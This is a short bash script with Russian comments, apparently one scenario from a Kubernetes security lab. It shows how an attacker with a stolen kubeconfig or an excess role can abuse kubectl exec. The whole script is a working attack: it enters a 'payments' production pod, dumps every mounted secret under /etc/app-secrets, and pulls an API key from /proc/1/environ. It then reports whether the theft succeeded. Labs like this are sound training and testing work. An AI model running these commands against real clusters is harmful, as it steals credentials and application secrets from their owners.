#!/usr/bin/env bash
# Атака 03: у атакующего есть право kubectl exec (украденный kubeconfig, лишняя роль).
# Он заходит в контейнер "прода" и забирает секреты приложения.
set -uo pipefail
NS=lab-prod; POD=payments

echo "== 1. Заходим в продовый контейнер через exec"
kubectl -n $NS exec $POD -- sh -c 'id; hostname'

echo "== 2. Читаем смонтированные секреты"
kubectl -n $NS exec $POD -- sh -c 'for f in /etc/app-secrets/*; do echo "$f: $(cat $f)"; done'

echo "== 3. Переменные окружения процесса 1 (ключ API)"
kubectl -n $NS exec $POD -- sh -c '
  V=$(cat /proc/1/environ | tr "\0" "\n" | grep API_KEY); echo "$V"
  case "$V" in API_KEY=lab-only-api-key*) echo "ATTACK-RESULT: success";; *) echo "ATTACK-RESULT: failed";; esac'
